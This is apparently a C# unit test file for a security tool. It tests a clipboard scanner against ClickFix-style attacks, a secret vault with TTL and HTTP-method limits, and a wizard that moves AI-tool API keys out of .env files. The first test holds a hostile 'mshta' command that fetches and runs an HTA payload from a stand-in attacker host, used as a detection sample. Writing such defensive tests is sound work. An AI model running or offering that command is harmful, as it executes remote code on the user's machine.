// SPDX-License-Identifier: GPL-3.0-or-later
using System;
using System.IO;
using System.Linq;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class V155ConnectWizardVaultClipboardTests
{
    [Fact]
    public void Clipboard_1MiB_streaming_scanner_catches_payload_buried_at_512KB()
    {
        var headPad = string.Join("\n", Enumerable.Repeat("# Benign comment line padding the beginning of a large script safely.", 6000));
        var tailPad = string.Join("\n", Enumerable.Repeat("# Additional benign comment line padding the tail of the script safely.", 6000));
        var buried = headPad + "\nmshta https://evil.example/payload.hta\n" + tailPad;

        Assert.True(buried.Length > 500_000 && buried.Length < 1_048_576);
        var result = ClipboardClickFixGuard.Inspect(buried);
        Assert.Equal(ClipboardVerdict.Block, result.Verdict);
    }

    [Fact]
    public void AgentSecretVault_enforces_TTL_and_allowed_HTTP_methods()
    {
        var dir = Path.Combine(Path.GetTempPath(), $"lt-vault-v155-{Guid.NewGuid():N}");
        Directory.CreateDirectory(dir);
        try
        {
            var vault = new AgentSecretVault(dir);

            // Live TTL + GET/HEAD-only policy
            var meta = vault.SetSecret(
                "read_only_api",
                "sk-live-secret-1234567890",
                allowedHost: "api.example.com",
                ttl: TimeSpan.FromHours(1),
                allowedMethods: ["GET", "HEAD"]);
            Assert.NotNull(meta.ExpiresUtc);
            Assert.False(meta.IsExpired);

            Assert.True(vault.TryGetSecretForHost("read_only_api", "api.example.com", "GET", out var got, isBodyContext: false, out _, out _));
            Assert.Equal("sk-live-secret-1234567890", got);

            // DELETE must be denied by method policy
            Assert.False(vault.TryGetSecretForHost("read_only_api", "api.example.com", "DELETE", out _, isBodyContext: false, out _, out var reason));
            Assert.Contains("DELETE", reason, StringComparison.OrdinalIgnoreCase);

            // Expired TTL must be denied
            vault.SetSecret("expired_key", "sk-old-secret-1234567890", ttl: TimeSpan.FromMilliseconds(1));
            System.Threading.Thread.Sleep(25);
            Assert.False(vault.TryGetSecretForHost("expired_key", "api.example.com", "GET", out _, isBodyContext: false, out _, out var ttlReason));
            Assert.Contains("TTL expired", ttlReason, StringComparison.OrdinalIgnoreCase);
        }
        finally
        {
            try { Directory.Delete(dir, recursive: true); } catch { }
        }
    }

    [Fact]
    public void ConnectAiToolWizard_previews_migrates_with_TTL_and_rolls_back_cleanly()
    {
        var root = Path.Combine(Path.GetTempPath(), $"lt-wizard-v155-{Guid.NewGuid():N}");
        var fakeProfile = Path.Combine(root, "profile");
        var vaultDir = Path.Combine(root, "vault");
        Directory.CreateDirectory(Path.Combine(fakeProfile, ".cursor"));
        Directory.CreateDirectory(Path.Combine(fakeProfile, ".claude"));
        Directory.CreateDirectory(vaultDir);

        var envPath = Path.Combine(root, ".env");
        const string originalEnv = "APP_ENV=dev\nOPENAI_API_KEY=sk-proj-test1234567890abcdef\nANTHROPIC_API_KEY=sk-ant-api03-test1234567890abcdef\n";
        File.WriteAllText(envPath, originalEnv);

        try
        {
            var vault = new AgentSecretVault(vaultDir);
            var wizard = new ConnectAiToolWizardService(vault, fakeProfile);

            var plan = wizard.BuildPlan(envPath);
            Assert.Contains(plan.DetectedTools, t => t.Id == "cursor" && t.Detected);
            Assert.Contains(plan.DetectedTools, t => t.Id == "claude-code" && t.Detected);
            Assert.Equal(2, plan.SecretsToMigrate.Count);
            Assert.Contains("lt_vault_openai_api_key", plan.DiffPreview, StringComparison.Ordinal);

            var apply = wizard.ApplyMigration(envPath, TimeSpan.FromHours(24));
            Assert.True(apply.Success);
            Assert.Equal(2, apply.MigratedCount);
            Assert.NotNull(apply.BackupFilePath);

            var migratedText = File.ReadAllText(envPath);
            Assert.Contains("OPENAI_API_KEY=lt_vault_openai_api_key", migratedText, StringComparison.Ordinal);
            Assert.Contains("ANTHROPIC_API_KEY=lt_vault_anthropic_api_key", migratedText, StringComparison.Ordinal);
            Assert.DoesNotContain("sk-proj-test1234567890abcdef", migratedText, StringComparison.Ordinal);

            // Verify secret is stored in Vault with host pin
            Assert.True(vault.TryGetSecretForHost("openai_api_key", "api.openai.com", out var openaiSecret));
            Assert.Equal("sk-proj-test1234567890abcdef", openaiSecret);

            // Rollback restores exact original .env
            var rollback = wizard.Rollback(envPath, apply.BackupFilePath!);
            Assert.True(rollback.Success);
            Assert.Equal(originalEnv, File.ReadAllText(envPath));
        }
        finally
        {
            try { Directory.Delete(root, recursive: true); } catch { }
        }
    }
}
